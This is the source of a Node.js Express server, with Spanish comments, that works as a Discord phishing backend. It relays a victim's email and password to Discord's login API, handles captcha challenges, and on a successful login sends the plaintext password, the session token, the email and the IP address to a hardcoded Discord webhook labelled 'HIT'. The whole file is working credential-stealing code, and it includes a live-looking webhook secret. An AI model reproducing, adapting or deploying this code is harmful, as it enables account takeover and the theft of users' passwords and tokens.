import express from 'express';
import axios from 'axios';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

// 1. Endpoint para obtener los parámetros del captcha
app.post('/api/captcha', async (req, res) => {
  const { email, password } = req.body;
  
  try {
    // Hacemos una petición "falsa" para que Discord nos pida el captcha
    const loginRes = await axios.post('https://discord.com/api/v9/auth/login', {
      login: email,
      password: password,
      undelete: false
    }, {
      headers: { 'Content-Type': 'application/json' },
      validateStatus: () => true
    });

    if (loginRes.status === 400 && loginRes.data.captcha_key) {
      // Discord nos devolvió los datos del captcha
      return res.json({
        sitekey: loginRes.data.captcha_sitekey,
        rqdata: loginRes.data.captcha_rqdata,
        service: loginRes.data.captcha_service
      });
    }
    
    // Si no pide captcha, devolvemos null
    return res.json({ sitekey: null });
  } catch (e) {
    return res.status(500).json({ error: 'error' });
  }
});

// 2. Endpoint para el login final con el token del captcha
app.post('/api/login', async (req, res) => {
  const { email, password, captchaToken, sitekey, rqdata, customWebhook } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const TARGET_WEBHOOK = customWebhook || DEFAULT_WEBHOOK;

  try {
    const payload = { login: email, password: password, undelete: false };
    
    // Si tenemos datos de captcha, los añadimos
    if (captchaToken && sitekey) {
      payload.captcha_key = captchaToken;
      payload.captcha_sitekey = sitekey;
      payload.captcha_rqdata = rqdata;
      payload.captcha_service = 'hcaptcha';
    }

    const loginRes = await axios.post('https://discord.com/api/v9/auth/login', payload, {
      headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0' },
      validateStatus: () => true
    });

    const data = loginRes.data;

    if (loginRes.status === 200 && data.token) {
      // Obtener datos del perfil
      const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
        headers: { 'Authorization': data.token }
      });
      const user = userReq.data;
      
      const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
      const creation = new Date(timestamp);
      const ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));

      const description = `
**<a:refresh:123456789> Refresh Cookie** | **<a:check:123456789> Check Cookie** | **<a:profile:123456789> Profile**
**➥ <a:arrow:123456789> ${user.username}**

**Account Created:** ${creation.toLocaleDateString('es-ES')}
**IP Location:** ${ip} 

👤 **Username**
\`${user.username}\`

🔥 **Password**
\`${password}\`

**About User**
\`\`\`Account Age : ${ageDays} Days\`\`\`

<:nitro:123456789> **Premium**
${user.premium_type ? '✅ Tiene Nitro' : '❌ Sin Nitro'}

<:discord:123456789> **Token**
|| \`${data.token}\` ||
`;

      await axios.post(TARGET_WEBHOOK, {
        username: 'HIT 🎯',
        embeds: [{
          color: 0x2b2d31,
          description: description,
          footer: { text: `ID: ${user.id} | ${email}` },
          timestamp: new Date().toISOString()
        }]
      }).catch(()=>{});

      return res.json({ success: true });
    } else if (loginRes.status === 400 && data.captcha_key) {
      return res.status(400).json({ error: 'captcha_required', sitekey: data.captcha_sitekey, rqdata: data.captcha_rqdata });
    } else {
      return res.status(401).json({ error: 'invalid_credentials' });
    }

  } catch (error) {
    console.error(error);
    return res.status(500).json({ error: 'server_error' });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
